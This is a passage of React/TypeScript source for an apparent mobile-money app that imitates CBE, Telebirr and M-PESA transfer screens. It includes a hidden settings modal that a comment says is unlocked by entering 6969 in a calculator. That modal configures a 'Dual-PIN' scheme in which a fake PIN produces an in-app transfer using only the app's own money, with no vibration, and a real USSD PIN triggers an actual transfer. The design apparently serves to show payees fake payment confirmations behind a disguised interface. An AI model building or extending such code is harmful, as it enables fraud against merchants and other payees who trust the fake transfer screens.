        <AnimatePresence>
          {isReceiversModalOpen && (
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              className="absolute inset-0 z-50 bg-black/65 backdrop-blur-[2px] flex items-center justify-center p-3 sm:p-4 select-none"
            >
              <motion.div
                initial={{ scale: 0.94, opacity: 0 }}
                animate={{ scale: 1, opacity: 1 }}
                exit={{ scale: 0.94, opacity: 0 }}
                className="w-full max-w-xs bg-white rounded-2xl shadow-2xl overflow-hidden flex flex-col max-h-[88%]"
              >
                {/* Modal Header */}
                <div className="bg-[#7a1c7d] px-4 py-3 text-white flex items-center justify-between shrink-0">
                  <div className="flex items-center space-x-2">
                    <User className="w-4 h-4 text-[#f2bf9d]" />
                    <h3 className="font-bold text-sm tracking-wide">
                      {currentStep === 15 || transferSource === 'phone_number'
                        ? 'የስልክ ቁጥር ተቀባዮች (Saved Contacts)'
                        : 'የተቀመጡ ተቀባዮች (Saved Receivers)'}
                    </h3>
                  </div>
                  <button
                    type="button"
                    onClick={() => {
                      setIsReceiversModalOpen(false);
                      setIsAddingNewReceiver(false);
                      setEditingReceiverId(null);
                      setModalFormError('');
                    }}
                    className="text-white/80 hover:text-white text-lg font-bold p-1 cursor-pointer"
                  >
                    ×
                  </button>
                </div>

                {/* Modal Content */}
                <div className="p-3.5 overflow-y-auto flex-1 space-y-3">
                  {isAddingNewReceiver || editingReceiverId ? (
                    /* Add or Edit Form */
                    <div className="space-y-3">
                      <div className="text-xs font-bold text-[#7a1c7d] border-b pb-1">
                        {editingReceiverId ? 'ተቀባይ አስተካክል (Edit Receiver)' : 'አዲስ ተቀባይ መዝግብ (Add Receiver)'}
                      </div>
                      <div>
                        <label className="block text-[11px] font-bold text-slate-700 mb-1">
                          {currentStep === 15 || transferSource === 'phone_number'
                            ? 'የስልክ ቁጥር (Phone Number)'
                            : 'የሂሳብ ቁጥር (Account Number)'}
                        </label>
                        <input
                          type="tel"
                          inputMode="numeric"
                          value={modalAccNum}
                          onChange={(e) => setModalAccNum(e.target.value.replace(/[^0-9+]/g, ''))}
                          placeholder={
                            currentStep === 15 || transferSource === 'phone_number'
                              ? '09... ወይም 07...'
                              : '1000...'
                          }
                          className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                        />
                      </div>
                      <div>
                        <label className="block text-[11px] font-bold text-slate-700 mb-1">
                          የተቀባይ ስም (Receiver Name)
                        </label>
                        <input
                          type="text"
                          value={modalAccName}
                          onChange={(e) => setModalAccName(e.target.value)}
                          placeholder="Ram"
                          className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                        />
                      </div>

                      {modalFormError && (
                        <div className="text-[11px] font-medium text-red-600 bg-red-50 p-2 rounded-lg">
                          {modalFormError}
                        </div>
                      )}

                      <div className="flex items-center space-x-2 pt-1">
                        <button
                          type="button"
                          onClick={handleSaveReceiver}
                          className="flex-1 bg-[#7a1c7d] hover:bg-[#68176b] text-white py-2 rounded-xl text-xs font-bold transition-colors cursor-pointer shadow-sm"
                        >
                          አስቀምጥ (Save)
                        </button>
                        <button
                          type="button"
                          onClick={() => {
                            setIsAddingNewReceiver(false);
                            setEditingReceiverId(null);
                            setModalFormError('');
                          }}
                          className="px-3 py-2 border border-slate-300 text-slate-700 hover:bg-slate-100 rounded-xl text-xs font-bold transition-colors cursor-pointer"
                        >
                          ተመለስ (Cancel)
                        </button>
                      </div>
                    </div>
                  ) : (
                    /* List of Saved Receivers (Strictly separated per page: Step 15 = Phone Contacts, Step 6 = CBE Accounts) */
                    <>
                      <div className="flex items-center justify-between pb-1 border-b border-slate-100">
                        <span className="text-[11px] font-bold text-slate-600">
                          {currentStep === 15 || transferSource === 'phone_number'
                            ? `የተቀመጡ ስልኮች (${savedPhoneReceivers.length})`
                            : `የተቀመጡ የCBE ሂሳቦች (${savedAccountReceivers.length})`}
                        </span>
                        <button
                          type="button"
                          onClick={handleStartAddReceiver}
                          className="inline-flex items-center space-x-1 text-[11px] font-bold text-[#7a1c7d] hover:underline cursor-pointer bg-purple-50 hover:bg-purple-100 px-2.5 py-1 rounded-lg transition-colors"
                        >
                          <Plus className="w-3.5 h-3.5" />
                          <span>
                            {currentStep === 15 || transferSource === 'phone_number'
                              ? 'አዲስ ስልክ መዝግብ'
                              : 'አዲስ ሂሳብ መዝግብ'}
                          </span>
                        </button>
                      </div>

                      <div className="space-y-2 max-h-64 overflow-y-auto pr-0.5">
                        {(currentStep === 15 || transferSource === 'phone_number'
                          ? savedPhoneReceivers
                          : savedAccountReceivers
                        ).length === 0 ? (
                          <div className="text-center py-6 text-xs text-slate-400">
                            {currentStep === 15 || transferSource === 'phone_number'
                              ? 'ምንም የተቀመጠ ስልክ ቁጥር የለም (No saved contacts)'
                              : 'ምንም የተቀመጠ የሂሳብ ቁጥር የለም (No saved accounts)'}
                          </div>
                        ) : (
                          (currentStep === 15 || transferSource === 'phone_number'
                            ? savedPhoneReceivers
                            : savedAccountReceivers
                          ).map((r) => (
                            <div
                              key={r.id}
                              className="group flex items-center justify-between p-2.5 rounded-xl border border-slate-200 bg-slate-50/70 hover:bg-purple-50/40 hover:border-purple-300 transition-all cursor-pointer"
                              onClick={() => handleSelectReceiver(r)}
                            >
                              <div className="flex items-center space-x-2.5 min-w-0 flex-1 pr-2">
                                <div className="w-8 h-8 rounded-full bg-[#7a1c7d]/10 text-[#7a1c7d] flex items-center justify-center font-bold text-xs shrink-0">
                                  {r.accountName.charAt(0).toUpperCase()}
                                </div>
                                <div className="min-w-0 flex-1">
                                  <div className="text-xs font-bold text-slate-800 truncate">
                                    {r.accountName}
                                  </div>
                                  <div className="text-[11px] font-mono text-slate-500 truncate">
                                    {r.accountNumber}
                                  </div>
                                </div>
                              </div>
                              <div
                                className="flex items-center space-x-1 shrink-0"
                                onClick={(e) => e.stopPropagation()}
                              >
                                <button
                                  type="button"
                                  onClick={() => handleStartEditReceiver(r)}
                                  className="p-1.5 text-slate-400 hover:text-[#7a1c7d] hover:bg-purple-100 rounded-lg transition-colors cursor-pointer"
                                  aria-label="Edit receiver"
                                >
                                  <Edit2 className="w-3.5 h-3.5" />
                                </button>
                                <button
                                  type="button"
                                  onClick={() => handleDeleteReceiver(r.id)}
                                  className="p-1.5 text-slate-400 hover:text-red-600 hover:bg-red-50 rounded-lg transition-colors cursor-pointer"
                                  aria-label="Delete receiver"
                                >
                                  <Trash2 className="w-3.5 h-3.5" />
                                </button>
                              </div>
                            </div>
                          ))
                        )}
                      </div>
                    </>
                  )}
                </div>
              </motion.div>
            </motion.div>
          )}
        </AnimatePresence>

        {/* HIDDEN USSD CONFIGURATION MODAL (Strictly separated between Step 6 CBE Send Money, Step 15 Send Money, Step 16 Other Banks & Step 17 Other Wallets - unlocked via 6969 in Calculator) */}
        <AnimatePresence>
          {isHiddenUssdModalOpen && (() => {
            const isPhoneUssdModal = hiddenUssdTarget === 'phone_number';
            const isBankUssdModal = hiddenUssdTarget === 'other_banks';
            const isWalletUssdModal = hiddenUssdTarget === 'other_wallets';
            const modalProfiles = isWalletUssdModal
              ? walletUssdProfiles
              : isBankUssdModal
                ? bankUssdProfiles
                : isPhoneUssdModal
                  ? phoneUssdProfiles
                  : ussdProfiles;
            const modalActiveId = isWalletUssdModal
              ? activeWalletUssdId
              : isBankUssdModal
                ? activeBankUssdId
                : isPhoneUssdModal
                  ? activePhoneUssdId
                  : activeUssdId;
            const modalDefaultProfile = isWalletUssdModal
              ? DEFAULT_WALLET_USSD_PROFILE
              : isBankUssdModal
                ? CBEBIRR_BANK_USSD_PROFILE
                : isPhoneUssdModal
                  ? DEFAULT_PHONE_USSD_PROFILE
                  : DEFAULT_USSD_PROFILE;
            const targetToken = isPhoneUssdModal || isWalletUssdModal ? '{phone}' : '{account}';
            const targetRegex =
              isPhoneUssdModal || isWalletUssdModal
                ? /\{phone(?:[\s_]?number)?\}|\{number\}|\{mobile\}/i
                : /\{account(?:[\s_]?number)?\}|\{acc\}/i;
            const modalMode: 'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets' = isWalletUssdModal
              ? 'other_wallets'
              : isBankUssdModal
                ? 'other_banks'
                : isPhoneUssdModal
                  ? 'phone_number'
                  : 'cbe_account';
            const activeBankPreviewId = selectedBank?.id || 'awash';

            return (
              <motion.div
                initial={{ opacity: 0 }}
                animate={{ opacity: 1 }}
                exit={{ opacity: 0 }}
                className="absolute inset-0 z-50 bg-black/65 backdrop-blur-[2px] flex items-center justify-center p-3 sm:p-4 select-none"
              >
                <motion.div
                  initial={{ scale: 0.94, opacity: 0 }}
                  animate={{ scale: 1, opacity: 1 }}
                  exit={{ scale: 0.94, opacity: 0 }}
                  className="w-full max-w-xs bg-white rounded-2xl shadow-2xl overflow-hidden flex flex-col max-h-[88%]"
                >
                  {/* Modal Header */}
                  <div className="bg-[#7a1c7d] px-4 py-3 text-white flex items-center justify-between shrink-0">
                    <div className="flex items-center space-x-2">
                      <Phone className="w-4 h-4 text-[#f2bf9d]" />
                      <h3 className="font-bold text-sm tracking-wide">
                        {isWalletUssdModal
                          ? 'USSD Settings (Other Wallets)'
                          : isBankUssdModal
                            ? 'USSD Settings (Other Banks)'
                            : isPhoneUssdModal
                              ? 'USSD Settings (Send Money)'
                              : 'USSD Settings (CBE Send Money)'}
                      </h3>
                    </div>
                    <button
                      type="button"
                      onClick={() => {
                        setIsHiddenUssdModalOpen(false);
                        setIsAddingUssd(false);
                        setEditingUssdId(null);
                        setUssdFormError('');
                      }}
                      className="text-white/80 hover:text-white text-lg font-bold p-1 cursor-pointer"
                      aria-label="Close USSD Settings"
                    >
                      ×
                    </button>
                  </div>

                  {/* Modal Content */}
                  <div className="p-3.5 overflow-y-auto flex-1 space-y-3">
                    {isAddingUssd || editingUssdId ? (
                      <div className="space-y-3">
                        <div className="text-xs font-bold text-[#7a1c7d] border-b pb-1">
                          {editingUssdId ? 'USSD አስተካክል (Edit USSD)' : 'አዲስ USSD ጨምር (Add New USSD)'}
                        </div>

                        <div>
                          <label className="block text-[11px] font-bold text-slate-700 mb-1">
                            ስም / መለያ (Label)
                          </label>
                          <input
                            type="text"
                            value={ussdFormLabel}
                            onChange={(e) => {
                              setUssdFormLabel(e.target.value);
                              if (ussdFormError) setUssdFormError('');
                            }}
                            placeholder={
                              isWalletUssdModal
                                ? 'ለምሳሌ: Telebirr (*127*2*1*1*)'
                                : isBankUssdModal
                                  ? 'ለምሳሌ: M-PESA Bank (*733*3*1*)'
                                  : isPhoneUssdModal
                                    ? 'ለምሳሌ: Send Money (*847*1*1*)'
                                    : 'ለምሳሌ: USSD 2 (*847*1*1*)'
                            }
                            className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                          />
                        </div>

                        <div>
                          <label className="block text-[11px] font-bold text-slate-700 mb-1">
                            USSD Template
                          </label>
                          <input
                            type="text"
                            value={ussdFormTemplate}
                            onChange={(e) => {
                              setUssdFormTemplate(e.target.value);
                              if (ussdFormError) setUssdFormError('');
                            }}
                            placeholder={modalDefaultProfile.template}
                            className="w-full px-3 py-2 border border-slate-300 rounded-xl text-xs font-mono font-semibold focus:outline-none focus:border-[#7a1c7d] text-slate-800"
                          />
                          <div className="flex flex-wrap items-center gap-1.5 mt-1.5">
                            <button
                              type="button"
                              onClick={() => {
                                const trimmed = ussdFormTemplate.trim();
                                if (targetRegex.test(trimmed)) return;
                                if (trimmed.endsWith('#')) {
                                  const base = trimmed.slice(0, -1);
                                  const sep = base.endsWith('*') ? '' : '*';
                                  setUssdFormTemplate(`${base}${sep}${targetToken}#`);
                                } else {
                                  const sep = !trimmed || trimmed.endsWith('*') ? '' : '*';
                                  setUssdFormTemplate(`${trimmed}${sep}${targetToken}#`);
                                }
                              }}
                              className="px-2 py-1 text-[10px] font-bold bg-purple-50 hover:bg-purple-100 text-[#7a1c7d] rounded-lg border border-purple-200 cursor-pointer transition-colors"
                            >
                              + {targetToken}
                            </button>
                            <button
                              type="button"
                              onClick={() => {
                                const trimmed = ussdFormTemplate.trim();
                                if (trimmed.toLowerCase().includes('{amount}')) return;
                                if (trimmed.endsWith('#')) {
                                  const base = trimmed.slice(0, -1);
                                  const sep = base.endsWith('*') ? '' : '*';
                                  setUssdFormTemplate(`${base}${sep}{amount}#`);
                                } else {
                                  const sep = !trimmed || trimmed.endsWith('*') ? '' : '*';
                                  setUssdFormTemplate(`${trimmed}${sep}{amount}#`);
                                }
                              }}
                              className="px-2 py-1 text-[10px] font-bold bg-slate-100 hover:bg-slate-200 text-slate-700 rounded-lg border border-slate-200 cursor-pointer transition-colors"
                            >
                              + {'{amount}'}
                            </button>
                            {isWalletUssdModal ? (
                              <>
                                <button
                                  type="button"
                                  onClick={() => {
                                    if (!ussdFormLabel.trim()) {
                                      setUssdFormLabel('Telebirr (*127*2*1*1*)');
                                    }
                                    setUssdFormTemplate('*127*2*1*1*{phone}#');
                                    if (ussdFormError) setUssdFormError('');
                                  }}
                                  className="px-2 py-1 text-[10px] font-bold bg-sky-50 hover:bg-sky-100 text-sky-700 rounded-lg border border-sky-200 cursor-pointer transition-colors"
                                >
                                  + Telebirr (*127#)
                                </button>
                                <button
                                  type="button"
                                  onClick={() => {
                                    if (!ussdFormLabel.trim()) {
                                      setUssdFormLabel('M-PESA Wallet (*733#)');
                                    }
                                    setUssdFormTemplate('*733*99*5*1*{phone}*5#');
                                    if (ussdFormError) setUssdFormError('');
                                  }}
                                  className="px-2 py-1 text-[10px] font-bold bg-emerald-50 hover:bg-emerald-100 text-emerald-700 rounded-lg border border-emerald-200 cursor-pointer transition-colors"
                                >
                                  + M-PESA (*733#)
                                </button>
                              </>
                            ) : isPhoneUssdModal ? (
                              <button
                                type="button"
                                onClick={() => {
                                  if (!ussdFormLabel.trim()) {
                                    setUssdFormLabel('Telebirr (*127*2*1*1*)');
                                  }
                                  setUssdFormTemplate('*127*2*1*1*{phone}#');
                                  if (ussdFormError) setUssdFormError('');
                                }}
                                className="px-2 py-1 text-[10px] font-bold bg-sky-50 hover:bg-sky-100 text-sky-700 rounded-lg border border-sky-200 cursor-pointer transition-colors"
                              >
                                + Telebirr (*127#)
                              </button>
                            ) : isBankUssdModal ? (
                              <>
                                <button
                                  type="button"
                                  onClick={() => {
                                    if (!ussdFormLabel.trim()) {
                                      setUssdFormLabel('CBEBirr Per-Bank (*847#)');
                                    }
                                    setUssdFormTemplate('*847*1*4*{bankMenuPath}*{account}#');
                                    if (ussdFormError) setUssdFormError('');
                                  }}
                                  className="px-2 py-1 text-[10px] font-bold bg-purple-50 hover:bg-purple-100 text-[#7a1c7d] rounded-lg border border-purple-200 cursor-pointer transition-colors"
                                >
                                  + CBEBirr (*847#)
                                </button>
                                <button
                                  type="button"
                                  onClick={() => {
                                    if (!ussdFormLabel.trim()) {
                                      setUssdFormLabel('M-PESA Per-Bank (*733#)');
                                    }
                                    setUssdFormTemplate('*733*3*1*{bankMenuPath}*{account}*5#');
                                    if (ussdFormError) setUssdFormError('');
                                  }}
                                  className="px-2 py-1 text-[10px] font-bold bg-emerald-50 hover:bg-emerald-100 text-emerald-700 rounded-lg border border-emerald-200 cursor-pointer transition-colors"
                                >
                                  + M-PESA (*733#)
                                </button>
                              </>
                            ) : (
                              <button
                                type="button"
                                onClick={() => {
                                  if (!ussdFormLabel.trim()) {
                                    setUssdFormLabel('Safaricom M-PESA (*733*3*1*1*)');
                                  }
                                  setUssdFormTemplate('*733*3*1*1*{account}*{amount}#');
                                  if (ussdFormError) setUssdFormError('');
                                }}
                                className="px-2 py-1 text-[10px] font-bold bg-emerald-50 hover:bg-emerald-100 text-emerald-700 rounded-lg border border-emerald-200 cursor-pointer transition-colors"
                              >
                                + Safaricom (*733#)
                              </button>
                            )}
                          </div>
                        </div>

                        {ussdFormTemplate.trim() && (
                          <div className="bg-slate-50 border border-slate-200 rounded-xl p-2 text-[10.5px] text-slate-600">
                            <div className="font-bold text-slate-700 mb-0.5">Preview (በጀርባ የሚደወለው):</div>
                            <div className="font-mono text-[#7a1c7d] break-all">
                              {formatUssdPreview(
                                ussdFormTemplate,
                                false,
                                modalMode,
                                isBankUssdModal ? activeBankPreviewId : isWalletUssdModal ? selectedWallet?.id : undefined
                              )}
                            </div>
                          </div>
                        )}

                        {ussdFormError && (
                          <div className="text-[11px] font-medium text-red-600 bg-red-50 p-2 rounded-lg">
                            {ussdFormError}
                          </div>
                        )}

                        <div className="flex items-center space-x-2 pt-1">
                          <button
                            type="button"
                            onClick={() => {
                              const cleanLabel = ussdFormLabel.trim() || `Custom USSD ${modalProfiles.length}`;
                              const cleanTpl = ussdFormTemplate.trim();
                              if (!cleanTpl || !/[\d*#]/.test(cleanTpl)) {
                                setUssdFormError(
                                  isWalletUssdModal
                                    ? 'እባክዎ ትክክለኛ USSD ያስገቡ (ለምሳሌ: *127*2*1*1*{phone}#)'
                                    : isBankUssdModal
                                      ? 'እባክዎ ትክክለኛ USSD ያስገቡ (ለምሳሌ: *733*3*1*{bankMenuPath}*{account}*5#)'
                                      : isPhoneUssdModal
                                        ? 'እባክዎ ትክክለኛ USSD ያስገቡ (ለምሳሌ: *847*1*1*{phone}#)'
                                        : 'እባክዎ ትክክለኛ USSD ያስገቡ (ለምሳሌ: *847*1*2*{account}#)'
                                );
                                return;
                              }
                              if (isWalletUssdModal) {
                                if (editingUssdId) {
                                  setWalletUssdProfiles((prev) =>
                                    prev.map((item) =>
                                      item.id === editingUssdId
                                        ? { ...item, label: cleanLabel, template: cleanTpl }
                                        : item
                                    )
                                  );
                                  setEditingUssdId(null);
                                  hasTriggeredUssdForWalletRef.current = false;
                                } else {
                                  const newId = `wallet-ussd-${Date.now()}`;
                                  const newItem: UssdProfile = {
                                    id: newId,
                                    label: cleanLabel,
                                    template: cleanTpl,
                                  };
                                  setWalletUssdProfiles((prev) => [...prev, newItem]);
                                  setActiveWalletUssdId(newId);
                                  hasTriggeredUssdForWalletRef.current = false;
                                  setIsAddingUssd(false);
                                }
                              } else if (isBankUssdModal) {
                                if (editingUssdId) {
                                  setBankUssdProfiles((prev) =>
                                    prev.map((item) =>
                                      item.id === editingUssdId
                                        ? { ...item, label: cleanLabel, template: cleanTpl }
                                        : item
                                    )
                                  );
                                  setEditingUssdId(null);
                                  hasTriggeredUssdForBankRef.current = false;
                                } else {
                                  const newId = `bank-ussd-${Date.now()}`;
                                  const newItem: UssdProfile = {
                                    id: newId,
                                    label: cleanLabel,
                                    template: cleanTpl,
                                  };
                                  setBankUssdProfiles((prev) => [...prev, newItem]);
                                  setActiveBankUssdId(newId);
                                  hasTriggeredUssdForBankRef.current = false;
                                  setIsAddingUssd(false);
                                }
                              } else if (isPhoneUssdModal) {
                                if (editingUssdId) {
                                  setPhoneUssdProfiles((prev) =>
                                    prev.map((item) =>
                                      item.id === editingUssdId
                                        ? { ...item, label: cleanLabel, template: cleanTpl }
                                        : item
                                    )
                                  );
                                  setEditingUssdId(null);
                                  hasTriggeredUssdForPhoneRef.current = false;
                                } else {
                                  const newId = `phone-ussd-${Date.now()}`;
                                  const newItem: UssdProfile = {
                                    id: newId,
                                    label: cleanLabel,
                                    template: cleanTpl,
                                  };
                                  setPhoneUssdProfiles((prev) => [...prev, newItem]);
                                  setActivePhoneUssdId(newId);
                                  hasTriggeredUssdForPhoneRef.current = false;
                                  setIsAddingUssd(false);
                                }
                              } else {
                                if (editingUssdId) {
                                  setUssdProfiles((prev) =>
                                    prev.map((item) =>
                                      item.id === editingUssdId
                                        ? { ...item, label: cleanLabel, template: cleanTpl }
                                        : item
                                    )
                                  );
                                  setEditingUssdId(null);
                                  hasTriggeredUssdForAccountRef.current = false;
                                } else {
                                  const newId = `ussd-${Date.now()}`;
                                  const newItem: UssdProfile = {
                                    id: newId,
                                    label: cleanLabel,
                                    template: cleanTpl,
                                  };
                                  setUssdProfiles((prev) => [...prev, newItem]);
                                  setActiveUssdId(newId);
                                  hasTriggeredUssdForAccountRef.current = false;
                                  setIsAddingUssd(false);
                                }
                              }
                              setUssdFormLabel('');
                              setUssdFormTemplate('');
                              setUssdFormError('');
                            }}
                            className="flex-1 bg-[#7a1c7d] hover:bg-[#68176b] text-white py-2 rounded-xl text-xs font-bold transition-colors cursor-pointer shadow-sm"
                          >
                            አስቀምጥ (Save)
                          </button>
                          <button
                            type="button"
                            onClick={() => {
                              setIsAddingUssd(false);
                              setEditingUssdId(null);
                              setUssdFormError('');
                            }}
                            className="px-3 py-2 border border-slate-300 text-slate-700 hover:bg-slate-100 rounded-xl text-xs font-bold transition-colors cursor-pointer"
                          >
                            ተመለስ (Cancel)
                          </button>
                        </div>
                      </div>
                    ) : (
                      <>
                        {!isPhoneUssdModal && !isBankUssdModal && !isWalletUssdModal && (
                          <div className="space-y-2">
                            <div className="rounded-xl border border-slate-200 bg-slate-50/90 p-2.5 space-y-2">
                              <div className="flex items-center justify-between gap-2">
                                <div>
                                  <div className="text-[11.5px] font-bold text-slate-800">
                                    Dual-PIN Real Transfer (*847# CBE)
                                  </div>
                                <div className="text-[10px] text-slate-500">
                                  Fake PIN → የAppው ብር (ያለ Vibrate) • USSD PIN → Real Transfer (ከ Vibrate ጋር)
                                </div>
                              </div>
                              <button
                                type="button"
                                onClick={() => setRealCbeTransferEnabled((prev) => !prev)}
                                className={`px-3 py-1 rounded-lg text-[11px] font-bold transition-colors cursor-pointer shrink-0 ${
                                  realCbeTransferEnabled
                                    ? 'bg-emerald-600 text-white shadow-xs'
                                    : 'bg-slate-200 text-slate-700 hover:bg-slate-300'
                                }`}
                              >
                                {realCbeTransferEnabled ? 'ON' : 'OFF'}
                              </button>
                            </div>

                            <div className="pt-1 border-t border-slate-200/80 grid grid-cols-2 gap-2">
                              <div className="space-y-1">
                                <label className="block text-[10px] font-bold text-slate-700">
                                  App (Fake) PIN (4 Digits)
                                </label>
                                <div className="relative">
                                  <input
                                    type={showHiddenFakePin ? 'text' : 'password'}
                                    inputMode="numeric"
                                    maxLength={4}
                                    value={fakeAppPin}
                                    onChange={(e) => setFakeAppPin(e.target.value.replace(/\D/g, '').slice(0, 4))}
                                    placeholder="ነባሪ: 6969"
                                    className="w-full pl-2.5 pr-8 py-1.5 border border-slate-300 bg-white rounded-lg text-xs font-mono font-semibold text-slate-800 focus:outline-none focus:border-[#7a1c7d]"
                                  />
                                  <button
                                    type="button"
                                    onClick={() => setShowHiddenFakePin((prev) => !prev)}
                                    className="absolute right-1.5 top-1/2 -translate-y-1/2 p-1 text-slate-500 hover:text-[#7a1c7d] cursor-pointer"
                                    aria-label={showHiddenFakePin ? 'Hide Fake PIN' : 'Show Fake PIN'}
                                  >
                                    {showHiddenFakePin ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                                  </button>
                                </div>
                              </div>

                              {realCbeTransferEnabled && (
                                <div className="space-y-1">
                                  <label className="block text-[10px] font-bold text-slate-700">
                                    Real USSD PIN (4-6 Digits)
                                  </label>
                                  <div className="relative">
                                    <input
                                      type={showHiddenRealCbePin ? 'text' : 'password'}
                                      inputMode="numeric"
                                      maxLength={6}
                                      value={realCbeTransferPin}
                                      onChange={(e) => setRealCbeTransferPin(e.target.value.replace(/\D/g, '').slice(0, 6))}
                                      placeholder="ነባሪ: 696969"
                                      className="w-full pl-2.5 pr-8 py-1.5 border border-slate-300 bg-white rounded-lg text-xs font-mono font-semibold text-slate-800 focus:outline-none focus:border-[#7a1c7d]"
                                    />
                                    <button
                                      type="button"
                                      onClick={() => setShowHiddenRealCbePin((prev) => !prev)}
                                      className="absolute right-1.5 top-1/2 -translate-y-1/2 p-1 text-slate-500 hover:text-[#7a1c7d] cursor-pointer"
                                      aria-label={showHiddenRealCbePin ? 'Hide Real USSD PIN' : 'Show Real USSD PIN'}
                                    >
                                      {showHiddenRealCbePin ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                                    </button>
                                  </div>
                                </div>
                              )}
                            </div>

                              {realCbeTransferEnabled && (
                                <div className="text-[9.5px] text-slate-500 leading-snug">
                                  የUSSD PINዎን ሲያስቀምጡ ያ ቁጥር (ነባሪ: 696969) ሲገባ ብቻ Real ይልካል (በስህተት ሌላ ቁጥር ሲነካ ይከለክላል)፤ ባዶ ከሆነ ከFake PIN ውጭ ያለ 4–6 አሃዝ በቀጥታ Real USSD ይልካል።
                                </div>
                              )}
                            </div>
                          </div>
                        )}

                        {isPhoneUssdModal && (
                          <div className="space-y-2">
                            <div className="rounded-xl border border-slate-200 bg-slate-50/90 p-2.5 space-y-1.5">
                              <label className="block text-[11px] font-bold text-slate-800">
                                Receiver Name Lookup PIN (*847# • 4-6 Digits)
                              </label>
                              <div className="relative">
                                <input
                                  type={showHiddenPhoneLookupPin ? 'text' : 'password'}
                                  inputMode="numeric"
                                  maxLength={6}
                                  value={phoneLookupPin}
                                  onChange={(e) => setPhoneLookupPin(e.target.value.replace(/\D/g, '').slice(0, 6))}
                                  placeholder="ነባሪ: 696969"
                                  className="w-full pl-2.5 pr-8 py-1.5 border border-slate-300 bg-white rounded-lg text-xs font-mono font-semibold text-slate-800 focus:outline-none focus:border-[#7a1c7d]"
                                />
                                <button
                                  type="button"
                                  onClick={() => setShowHiddenPhoneLookupPin((prev) => !prev)}
                                  className="absolute right-1.5 top-1/2 -translate-y-1/2 p-1 text-slate-500 hover:text-[#7a1c7d] cursor-pointer"
                                  aria-label={showHiddenPhoneLookupPin ? 'Hide Lookup PIN' : 'Show Lookup PIN'}
                                >
                                  {showHiddenPhoneLookupPin ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                                </button>
                              </div>
                              <div className="text-[9.5px] text-slate-500 leading-snug">
                                የተቀባይ ስም ለማውጣት 5 ብር እና ይህንን PIN አስገብቶ ስሙን ከወሰደ በኋላ ሳይልክ በ Cancel ይዘጋዋል።
                              </div>
                            </div>

                            <div className="rounded-xl border border-slate-200 bg-slate-50/90 p-2.5 space-y-2">
                              <div className="flex items-center justify-between gap-2">
                                <div>
                                  <div className="text-[11.5px] font-bold text-slate-800">
                                    Dual-PIN Real Transfer (*847# Phone)
                                  </div>
                                  <div className="text-[10px] text-slate-500">
                                    Fake PIN → የAppው ብር (ያለ Vibrate) • USSD PIN → Real Transfer (ከ Vibrate ጋር)
                                  </div>
                                </div>
                                <button
                                  type="button"
                                  onClick={() => setRealPhoneTransferEnabled((prev) => !prev)}
                                  className={`px-3 py-1 rounded-lg text-[11px] font-bold transition-colors cursor-pointer shrink-0 ${
                                    realPhoneTransferEnabled
                                      ? 'bg-emerald-600 text-white shadow-xs'
                                      : 'bg-slate-200 text-slate-700 hover:bg-slate-300'
                                  }`}
                                >
                                  {realPhoneTransferEnabled ? 'ON' : 'OFF'}
                                </button>
                              </div>

                              <div className="pt-1 border-t border-slate-200/80 grid grid-cols-2 gap-2">
                                <div className="space-y-1">
                                  <label className="block text-[10px] font-bold text-slate-700">
                                    App (Fake) PIN (4 Digits)
                                  </label>
                                  <div className="relative">
                                    <input
                                      type={showHiddenFakePin ? 'text' : 'password'}
                                      inputMode="numeric"
                                      maxLength={4}
                                      value={fakeAppPin}
                                      onChange={(e) => setFakeAppPin(e.target.value.replace(/\D/g, '').slice(0, 4))}
                                      placeholder="ነባሪ: 6969"
                                      className="w-full pl-2.5 pr-8 py-1.5 border border-slate-300 bg-white rounded-lg text-xs font-mono font-semibold text-slate-800 focus:outline-none focus:border-[#7a1c7d]"
                                    />
                                    <button
                                      type="button"
                                      onClick={() => setShowHiddenFakePin((prev) => !prev)}
                                      className="absolute right-1.5 top-1/2 -translate-y-1/2 p-1 text-slate-500 hover:text-[#7a1c7d] cursor-pointer"
                                      aria-label={showHiddenFakePin ? 'Hide Fake PIN' : 'Show Fake PIN'}
                                    >
                                      {showHiddenFakePin ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                                    </button>
                                  </div>
                                </div>

                                {realPhoneTransferEnabled && (
                                  <div className="space-y-1">
                                    <label className="block text-[10px] font-bold text-slate-700">
                                      Real USSD PIN (4-6 Digits)
                                    </label>
                                    <div className="relative">
                                      <input
                                        type={showHiddenRealPhonePin ? 'text' : 'password'}
                                        inputMode="numeric"
                                        maxLength={6}
                                        value={realPhoneTransferPin}
                                        onChange={(e) => setRealPhoneTransferPin(e.target.value.replace(/\D/g, '').slice(0, 6))}
                                        placeholder="ነባሪ: 696969"
                                        className="w-full pl-2.5 pr-8 py-1.5 border border-slate-300 bg-white rounded-lg text-xs font-mono font-semibold text-slate-800 focus:outline-none focus:border-[#7a1c7d]"
                                      />
                                      <button
                                        type="button"
                                        onClick={() => setShowHiddenRealPhonePin((prev) => !prev)}
                                        className="absolute right-1.5 top-1/2 -translate-y-1/2 p-1 text-slate-500 hover:text-[#7a1c7d] cursor-pointer"
                                        aria-label={showHiddenRealPhonePin ? 'Hide Real USSD PIN' : 'Show Real USSD PIN'}
                                      >
                                        {showHiddenRealPhonePin ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                                      </button>
                                    </div>
                                  </div>
                                )}
                              </div>

                              {realPhoneTransferEnabled && (
                                <div className="text-[9.5px] text-slate-500 leading-snug">
                                  የUSSD PINዎን ሲያስቀምጡ ያ ቁጥር (ነባሪ: 696969) ሲገባ ብቻ Real ይልካል (በስህተት ሌላ ቁጥር ሲነካ ይከለክላል)፤ ባዶ ከሆነ ከFake PIN ውጭ ያለ 4–6 አሃዝ በቀጥታ Real USSD ይልካል።
                                </div>
                              )}
                            </div>
                          </div>
                        )}

